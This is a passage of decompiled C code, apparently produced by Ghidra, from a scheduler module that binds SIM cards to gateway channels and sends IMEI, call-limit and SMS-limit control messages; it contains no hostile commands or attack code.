  if (local_64 == 0) {
    dump_idle_cli(param_1);
    return;
  }
  piVar2 = (int *)datalist_itdata(local_64);
  iVar3 = get_group_by_id((short)piVar2[0xb]);
  if (((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x18] == 0)) &&
      ((piVar2[0x1a] == 0 && ((short)piVar2[0xb] != 0)))) && (*(char *)((int)piVar2 + 0xb2) == '\0')
     ) {
    local_50 = (int *)0x0;
    local_4c = 0;
    for (local_60 = datalist_first(*(undefined4 *)(param_1 + 4)); local_60 != 0;
        local_60 = datalist_next(local_60)) {
      piVar4 = (int *)datalist_itdata(local_60);
      if ((((piVar4[0x18] == 0) && (piVar4[0x1a] == 0)) &&
          (((char)piVar4[0x24] != '\0' &&
           (((piVar4[0x1f] != 0 && (piVar4[0x21] != 0)) &&
            ((short)piVar4[0xb] == (short)piVar2[0xb])))))) && ((int *)piVar2[0x19] != piVar4)) {
        if (local_50 == (int *)0x0) {
          local_4c = piVar4[0x28];
          local_50 = piVar4;
        }
        else if ((uint)piVar4[0x28] < local_4c) {
          local_50 = piVar4;
        }
      }
    }
    if (local_50 == (int *)0x0) {
      if (((piVar2[0x19] != 0) && (*(char *)(piVar2[0x19] + 0x90) != '\0')) &&
         ((*(int *)(piVar2[0x19] + 0x7c) != 0 &&
          ((*(int *)(piVar2[0x19] + 0x84) != 0 && (*(int *)(piVar2[0x19] + 0x60) == 0)))))) {
        for (local_5c = datalist_first(*(undefined4 *)(param_1 + 8)); local_5c != 0;
            local_5c = datalist_next(local_5c)) {
          piVar4 = (int *)datalist_itdata(local_5c);
          if (((((piVar4 != piVar2) && (piVar4[0x18] == 0)) && (piVar4[0x19] != 0)) &&
              (((*(int *)(piVar4[0x19] + 0x60) == 0 && (*(char *)(piVar4[0x19] + 0x90) == '\0')) &&
               ((*(int *)(piVar4[0x19] + 0x7c) == 0 &&
                ((*(int *)(piVar4[0x19] + 0x84) == 0 && (piVar4[0x1a] == 0)))))))) &&
             ((short)piVar4[0xb] == (short)piVar2[0xb])) {
            if ((piVar4[0x19] != 0) && (piVar2[0x19] != 0)) {
              piVar2[0x1a] = 0;
              piVar2[0x18] = piVar4[0x19];
              *(undefined4 *)(piVar2[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar2[0x18] + 0x60) = piVar2;
              *(undefined2 *)(piVar2[0x18] + 0x9c) = *(undefined2 *)((int)piVar2 + 0x2e);
              *(int *)(piVar2[0x18] + 0xa0) = *(int *)(piVar2[0x18] + 0xa0) + 1;
              *(undefined1 *)(piVar2 + 0x29) = *(undefined1 *)(piVar2[0x18] + 0xa4);
              if (0xfffffff0 < *(uint *)(piVar2[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar2[0xb]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x1a] = 0;
              piVar4[0x18] = piVar2[0x19];
              *(undefined4 *)(piVar4[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar4[0x18] + 0x60) = piVar4;
              *(undefined2 *)(piVar4[0x18] + 0x9c) = *(undefined2 *)((int)piVar4 + 0x2e);
              *(int *)(piVar4[0x18] + 0xa0) = *(int *)(piVar4[0x18] + 0xa0) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar4[0xb]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x29) = *(undefined1 *)(piVar4[0x18] + 0xa4);
              piVar2[0x19] = piVar2[0x18];
              piVar4[0x19] = piVar4[0x18];
              send_binding_state2(piVar2,1);
              send_binding_state2(piVar4,1);
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x1e);
              if (local_scheduler != 0) {
                set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
                set_binding_info(*(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10]);
              }
              if (local_scheduler != 0) {
                set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
              }
              if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
                dlog(0,"scheduler_force","scheduler.c",0xe1,"cli%d imei=%s",piVar2[10],
                     *(undefined4 *)(piVar2[0x18] + 0x58));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x0805453f;
              }
              if ((char)piVar2[0x29] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_08054673;
              }
              if ((char)piVar2[0x29] != '\x03') goto LAB_08054673;
              if (*(int *)(piVar2[0x18] + 0x58) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x08054602;
              }
              if (*(int *)(piVar2[0x18] + 0x58) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_08054673;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x1a] = 0;
      local_50[0x1a] = 0;
      send_sys_state(*(undefined4 *)(*local_50 + 0x14),(short)local_50[0xb],local_50[10],0,
                     "SIM sleep 0");
      local_50[0x18] = (int)piVar2;
      local_50[0x28] = local_50[0x28] + 1;
      if (0xfffffff0 < (uint)local_50[0x28]) {
        clear_sim_binding_count(param_1,(short)local_50[0xb]);
      }
      *(undefined2 *)(local_50 + 0x27) = *(undefined2 *)((int)piVar2 + 0x2e);
      piVar2[0x18] = (int)local_50;
      piVar2[0x19] = (int)local_50;
      *(char *)(piVar2 + 0x29) = (char)local_50[0x29];
      send_binding_state2(piVar2,1);
      send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)local_50[0xb],local_50[10],piVar2[10],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
        set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
      }
      if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
        dlog(0,"scheduler_force","scheduler.c",0xd0,"cli%d imei=%s",piVar2[10],
             *(undefined4 *)(piVar2[0x18] + 0x58));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x18] + 0x58);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        *(undefined1 *)((int)piVar2 + 0xb1) = 5;
      }
      else if ((char)piVar2[0x29] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x29] == '\x03') {
        if (*(int *)(piVar2[0x18] + 0x58) == 0) {
          if (*(int *)(piVar2[0x18] + 0x58) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x18] + 0x58);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_44 = -1;
      local_40 = 0xffffffff;
      local_3c = 0xffffffff;
      if (*(int *)(piVar2[0x18] + 0x98) != 0) {
        local_44 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
        local_40 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
        local_3c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
      }
      dlog(0,"scheduler_force","scheduler.c",0xd0,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
           local_44,local_40,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89)
           ,(int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                      *(undefined4 *)(piVar2[0x18] + 0x80),local_44,local_40,
                      (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                      (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
      if (local_44 == -1) {
        local_a0 = -1;
      }
      else {
        local_a0 = local_44 / 0x3c;
      }
      if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
        local_9c = -1;
      }
      else {
        local_9c = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_9c,
                 local_a0,local_40,0,0,0);
      send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_3c,1);
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                         *(undefined4 *)(piVar2[0x18] + 0x84),local_3c);
    }
  }
  goto LAB_08054f05;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08054602:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  goto LAB_08054673;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x0805453f:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  *(undefined1 *)((int)piVar2 + 0xb1) = 5;
LAB_08054673:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_30 = -1;
  local_2c = 0xffffffff;
  local_28 = 0xffffffff;
  if (*(int *)(piVar2[0x18] + 0x98) != 0) {
    local_30 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
    local_2c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
    local_28 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
  }
  dlog(0,"scheduler_force","scheduler.c",0xe1,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
       local_30,local_2c,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
       (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
  send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                  *(undefined4 *)(piVar2[0x18] + 0x80),local_30,local_2c,
                  (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                  (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
  if (local_30 == -1) {
    local_8c = -1;
  }
  else {
    local_8c = local_30 / 0x3c;
  }
  if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
    local_88 = -1;
  }
  else {
    local_88 = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_88,local_8c,
             local_2c,0,0,0);
  send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_28,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                     *(undefined4 *)(piVar2[0x18] + 0x84),local_28);
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x14
                );
  send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar4[10],*(undefined1 *)((int)piVar4 + 0x32),0x1e
                );
  if (local_scheduler != 0) {
    set_module_state(*(undefined4 *)(piVar4[0x18] + 0x28),&DAT_0806a6a8);
  }
  if (((char)piVar4[0x29] == '\x02') && (*(int *)(piVar4[0x18] + 0x58) != 0)) {
    dlog(0,"scheduler_force","scheduler.c",0xe1,"cli%d imei=%s",piVar4[10],
         *(undefined4 *)(piVar4[0x18] + 0x58));
    uVar5 = 0xffffffff;
    pcVar6 = *(char **)(piVar4[0x18] + 0x58);
    do {
      if (uVar5 == 0) break;
      uVar5 = uVar5 - 1;
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    } while (cVar1 != '\0');
    send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    *(undefined1 *)((int)piVar4 + 0xb1) = 5;
  }
  else if ((char)piVar4[0x29] == '\x01') {
    send_ctl_msg(piVar4,0x2a,0,0,1);
  }
  else if ((char)piVar4[0x29] == '\x03') {
    if (*(int *)(piVar4[0x18] + 0x58) == 0) {
      if (*(int *)(piVar4[0x18] + 0x58) == 0) {
        send_ctl_msg(piVar4,0x2a,0,0,1);
      }
    }
    else {
      uVar5 = 0xffffffff;
      pcVar6 = *(char **)(piVar4[0x18] + 0x58);
      do {
        if (uVar5 == 0) break;
        uVar5 = uVar5 - 1;
        cVar1 = *pcVar6;
        pcVar6 = pcVar6 + 1;
      } while (cVar1 != '\0');
      send_ctl_msg(piVar4,0x2b,*(undefined4 *)(piVar4[0x18] + 0x58),~uVar5 - 1,1);
    }
  }
  send_ctl_msg(piVar4,0x28,0,0,1);
  local_20 = -1;
  local_1c = 0xffffffff;
  local_18 = 0xffffffff;
  if (*(int *)(piVar4[0x18] + 0x98) != 0) {
    local_20 = *(int *)(*(int *)(piVar4[0x18] + 0x98) + 0x1c);
    local_1c = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x20);
    local_18 = *(undefined4 *)(*(int *)(piVar4[0x18] + 0x98) + 0x28);
  }
  dlog(0,"scheduler_force","scheduler.c",0xe1,
       "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
       ,piVar4[10],*(undefined4 *)(piVar4[0x18] + 0x7c),*(undefined4 *)(piVar4[0x18] + 0x80),
       local_20,local_1c,(int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
       (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b));
  send_limit_time(piVar4,0x2d,*(undefined4 *)(piVar4[0x18] + 0x7c),
                  *(undefined4 *)(piVar4[0x18] + 0x80),local_20,local_1c,
                  (int)*(char *)(piVar4[0x18] + 0x88),(int)*(char *)(piVar4[0x18] + 0x89),
                  (int)*(char *)(piVar4[0x18] + 0x8a),(int)*(char *)(piVar4[0x18] + 0x8b),1);
  if (local_20 == -1) {
    local_78 = -1;
  }
  else {
    local_78 = local_20 / 0x3c;
  }
  if (*(int *)(piVar4[0x18] + 0x7c) == -1) {
    local_74 = -1;
  }
  else {
    local_74 = *(int *)(piVar4[0x18] + 0x7c) / 0x3c;
  }
  send_dev_called_time
            (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),local_74,local_78,
             local_1c,0,0,0);
  send_limit_sms(piVar4,0x2e,*(undefined4 *)(piVar4[0x18] + 0x84),local_18,1);
  send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar4[0x18] + 0x28),
                     *(undefined4 *)(piVar4[0x18] + 0x84),local_18);
LAB_08054f05:
  local_64 = datalist_next(local_64);
  goto LAB_08054f13;
}



/* FUNCTION scheduler_force2 @ 08054f33 */

void scheduler_force2(int param_1)

{
  char cVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  uint uVar5;
  char *pcVar6;
  int local_a0;
  int local_9c;
  int local_8c;
  int local_88;
  int local_78;
  int local_74;
  int local_64;
  int local_60;
  int local_5c;
  int *local_50;
  uint local_4c;
  int local_44;
  undefined4 local_40;
  undefined4 local_3c;
  int local_30;
  undefined4 local_2c;
  undefined4 local_28;
  int local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_64 = datalist_first(*(undefined4 *)(param_1 + 8));
LAB_0805660c:
  if (local_64 == 0) {
    dump_idle_cli(param_1);
    return;
  }
  piVar2 = (int *)datalist_itdata(local_64);
  iVar3 = get_group_by_id((short)piVar2[0xb]);
  if (((((iVar3 != 0) && (*(char *)(iVar3 + 0x1d) != '\0')) && (piVar2[0x18] == 0)) &&
      ((piVar2[0x1a] == 0 && ((short)piVar2[0xb] != 0)))) && (*(char *)((int)piVar2 + 0xb2) == '\0')
     ) {
    local_50 = (int *)0x0;
    local_4c = 0;
    for (local_60 = datalist_first(*(undefined4 *)(param_1 + 4)); local_60 != 0;
        local_60 = datalist_next(local_60)) {
      piVar4 = (int *)datalist_itdata(local_60);
      if (((piVar4[0x18] == 0) && ((short)piVar4[0xb] == (short)piVar2[0xb])) &&
         (((char)piVar4[0x24] != '\0' &&
          (((piVar4[0x1f] != 0 && (piVar4[0x21] != 0)) && ((int *)piVar2[0x19] != piVar4)))))) {
        if (local_50 == (int *)0x0) {
          local_4c = piVar4[0x28];
          local_50 = piVar4;
        }
        else if ((uint)piVar4[0x28] < local_4c) {
          local_50 = piVar4;
        }
      }
    }
    if (local_50 == (int *)0x0) {
      if (((piVar2[0x19] != 0) && (*(char *)(piVar2[0x19] + 0x90) != '\0')) &&
         ((*(int *)(piVar2[0x19] + 0x7c) != 0 &&
          ((*(int *)(piVar2[0x19] + 0x84) != 0 && (*(int *)(piVar2[0x19] + 0x60) == 0)))))) {
        for (local_5c = datalist_first(*(undefined4 *)(param_1 + 8)); local_5c != 0;
            local_5c = datalist_next(local_5c)) {
          piVar4 = (int *)datalist_itdata(local_5c);
          if (((((piVar4 != piVar2) && (piVar4[0x18] == 0)) && (piVar4[0x19] != 0)) &&
              (((*(int *)(piVar4[0x19] + 0x60) == 0 && (*(char *)(piVar4[0x19] + 0x90) == '\0')) &&
               ((*(int *)(piVar4[0x19] + 0x7c) == 0 &&
                ((*(int *)(piVar4[0x19] + 0x84) == 0 && (piVar4[0x1a] == 0)))))))) &&
             ((short)piVar4[0xb] == (short)piVar2[0xb])) {
            if ((piVar4[0x19] != 0) && (piVar2[0x19] != 0)) {
              piVar2[0x1a] = 0;
              piVar2[0x18] = piVar4[0x19];
              *(undefined4 *)(piVar2[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar2 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar2[0x18] + 0x60) = piVar2;
              *(undefined2 *)(piVar2[0x18] + 0x9c) = *(undefined2 *)((int)piVar2 + 0x2e);
              *(int *)(piVar2[0x18] + 0xa0) = *(int *)(piVar2[0x18] + 0xa0) + 1;
              *(undefined1 *)(piVar2 + 0x29) = *(undefined1 *)(piVar2[0x18] + 0xa4);
              if (0xfffffff0 < *(uint *)(piVar2[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar2[0xb]);
              }
              stop_timer(piVar2[6]);
              piVar4[0x1a] = 0;
              piVar4[0x18] = piVar2[0x19];
              *(undefined4 *)(piVar4[0x18] + 0x68) = 0;
              send_sys_state(*(undefined4 *)(*piVar4 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),0,"SIM sleep 0");
              *(int **)(piVar4[0x18] + 0x60) = piVar4;
              *(undefined2 *)(piVar4[0x18] + 0x9c) = *(undefined2 *)((int)piVar4 + 0x2e);
              *(int *)(piVar4[0x18] + 0xa0) = *(int *)(piVar4[0x18] + 0xa0) + 1;
              if (0xfffffff0 < *(uint *)(piVar4[0x18] + 0xa0)) {
                clear_sim_binding_count(param_1,(short)piVar4[0xb]);
              }
              stop_timer(piVar4[6]);
              *(undefined1 *)(piVar4 + 0x29) = *(undefined1 *)(piVar4[0x18] + 0xa4);
              piVar2[0x19] = piVar2[0x18];
              piVar4[0x19] = piVar4[0x18];
              send_binding_state2(piVar2,1);
              send_binding_state2(piVar4,1);
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar2[0xb],
                             *(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10],"channel bind");
              send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)piVar4[0xb],
                             *(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10],"channel bind");
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x14);
              send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],
                             *(undefined1 *)((int)piVar2 + 0x32),0x1e);
              if (local_scheduler != 0) {
                set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
                set_binding_info(*(undefined4 *)(piVar4[0x18] + 0x28),piVar4[10]);
              }
              if (local_scheduler != 0) {
                set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
              }
              if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
                dlog(0,"scheduler_force2","scheduler.c",0x119,"cli%d imei=%s",piVar2[10],
                     *(undefined4 *)(piVar2[0x18] + 0x58));
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x08055c38;
              }
              if ((char)piVar2[0x29] == '\x01') {
                send_ctl_msg(piVar2,0x2a,0,0,1);
                goto LAB_08055d6c;
              }
              if ((char)piVar2[0x29] != '\x03') goto LAB_08055d6c;
              if (*(int *)(piVar2[0x18] + 0x58) != 0) {
                uVar5 = 0xffffffff;
                pcVar6 = *(char **)(piVar2[0x18] + 0x58);
                goto code_r0x08055cfb;
              }
              if (*(int *)(piVar2[0x18] + 0x58) == 0) {
                send_ctl_msg(piVar2,0x2a,0,0,1);
              }
              goto LAB_08055d6c;
            }
            break;
          }
        }
      }
    }
    else {
      piVar2[0x1a] = 0;
      local_50[0x1a] = 0;
      send_sys_state(*(undefined4 *)(*local_50 + 0x14),(short)local_50[0xb],local_50[10],0,
                     "SIM sleep 0");
      local_50[0x18] = (int)piVar2;
      local_50[0x28] = local_50[0x28] + 1;
      if (0xfffffff0 < (uint)local_50[0x28]) {
        clear_sim_binding_count(param_1,(short)local_50[0xb]);
      }
      *(undefined2 *)(local_50 + 0x27) = *(undefined2 *)((int)piVar2 + 0x2e);
      piVar2[0x18] = (int)local_50;
      piVar2[0x19] = (int)local_50;
      *(char *)(piVar2 + 0x29) = (char)local_50[0x29];
      send_binding_state2(piVar2,1);
      send_sys_state(*(undefined4 *)(param_1 + 0x14),(short)local_50[0xb],local_50[10],piVar2[10],
                     "channel bind");
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x14);
      send_dev_state(*(undefined4 *)(param_1 + 0x14),piVar2[10],*(undefined1 *)((int)piVar2 + 0x32),
                     0x1e);
      if (local_scheduler != 0) {
        set_module_state(*(undefined4 *)(piVar2[0x18] + 0x28),&DAT_0806a6a8);
        set_binding_info(*(undefined4 *)(piVar2[0x18] + 0x28),piVar2[10]);
      }
      if (((char)piVar2[0x29] == '\x02') && (*(int *)(piVar2[0x18] + 0x58) != 0)) {
        dlog(0,"scheduler_force2","scheduler.c",0x107,"cli%d imei=%s",piVar2[10],
             *(undefined4 *)(piVar2[0x18] + 0x58));
        uVar5 = 0xffffffff;
        pcVar6 = *(char **)(piVar2[0x18] + 0x58);
        do {
          if (uVar5 == 0) break;
          uVar5 = uVar5 - 1;
          cVar1 = *pcVar6;
          pcVar6 = pcVar6 + 1;
        } while (cVar1 != '\0');
        send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        *(undefined1 *)((int)piVar2 + 0xb1) = 5;
      }
      else if ((char)piVar2[0x29] == '\x01') {
        send_ctl_msg(piVar2,0x2a,0,0,1);
      }
      else if ((char)piVar2[0x29] == '\x03') {
        if (*(int *)(piVar2[0x18] + 0x58) == 0) {
          if (*(int *)(piVar2[0x18] + 0x58) == 0) {
            send_ctl_msg(piVar2,0x2a,0,0,1);
          }
        }
        else {
          uVar5 = 0xffffffff;
          pcVar6 = *(char **)(piVar2[0x18] + 0x58);
          do {
            if (uVar5 == 0) break;
            uVar5 = uVar5 - 1;
            cVar1 = *pcVar6;
            pcVar6 = pcVar6 + 1;
          } while (cVar1 != '\0');
          send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
        }
      }
      send_ctl_msg(piVar2,0x28,0,0,1);
      local_44 = -1;
      local_40 = 0xffffffff;
      local_3c = 0xffffffff;
      if (*(int *)(piVar2[0x18] + 0x98) != 0) {
        local_44 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
        local_40 = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
        local_3c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x28);
      }
      dlog(0,"scheduler_force2","scheduler.c",0x107,
           "cli%d limit_t=%d unit=%d sch_rm_time=%d sch_rm_count=%d no_ring_limit=%d no_answer_limit=%d short_call_limit=%d short_time=%d"
           ,piVar2[10],*(undefined4 *)(piVar2[0x18] + 0x7c),*(undefined4 *)(piVar2[0x18] + 0x80),
           local_44,local_40,(int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89)
           ,(int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b));
      send_limit_time(piVar2,0x2d,*(undefined4 *)(piVar2[0x18] + 0x7c),
                      *(undefined4 *)(piVar2[0x18] + 0x80),local_44,local_40,
                      (int)*(char *)(piVar2[0x18] + 0x88),(int)*(char *)(piVar2[0x18] + 0x89),
                      (int)*(char *)(piVar2[0x18] + 0x8a),(int)*(char *)(piVar2[0x18] + 0x8b),1);
      if (local_44 == -1) {
        local_a0 = -1;
      }
      else {
        local_a0 = local_44 / 0x3c;
      }
      if (*(int *)(piVar2[0x18] + 0x7c) == -1) {
        local_9c = -1;
      }
      else {
        local_9c = *(int *)(piVar2[0x18] + 0x7c) / 0x3c;
      }
      send_dev_called_time
                (*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),local_9c,
                 local_a0,local_40,0,0,0);
      send_limit_sms(piVar2,0x2e,*(undefined4 *)(piVar2[0x18] + 0x84),local_3c,1);
      send_dev_sms_limit(*(undefined4 *)(param_1 + 0x14),*(undefined4 *)(piVar2[0x18] + 0x28),
                         *(undefined4 *)(piVar2[0x18] + 0x84),local_3c);
    }
  }
  goto LAB_080565fe;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08055cfb:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  goto LAB_08055d6c;
  while( true ) {
    uVar5 = uVar5 - 1;
    cVar1 = *pcVar6;
    pcVar6 = pcVar6 + 1;
    if (cVar1 == '\0') break;
code_r0x08055c38:
    if (uVar5 == 0) break;
  }
  send_ctl_msg(piVar2,0x2b,*(undefined4 *)(piVar2[0x18] + 0x58),~uVar5 - 1,1);
  *(undefined1 *)((int)piVar2 + 0xb1) = 5;
LAB_08055d6c:
  send_ctl_msg(piVar2,0x28,0,0,1);
  local_30 = -1;
  local_2c = 0xffffffff;
  local_28 = 0xffffffff;
  if (*(int *)(piVar2[0x18] + 0x98) != 0) {
    local_30 = *(int *)(*(int *)(piVar2[0x18] + 0x98) + 0x1c);
    local_2c = *(undefined4 *)(*(int *)(piVar2[0x18] + 0x98) + 0x20);
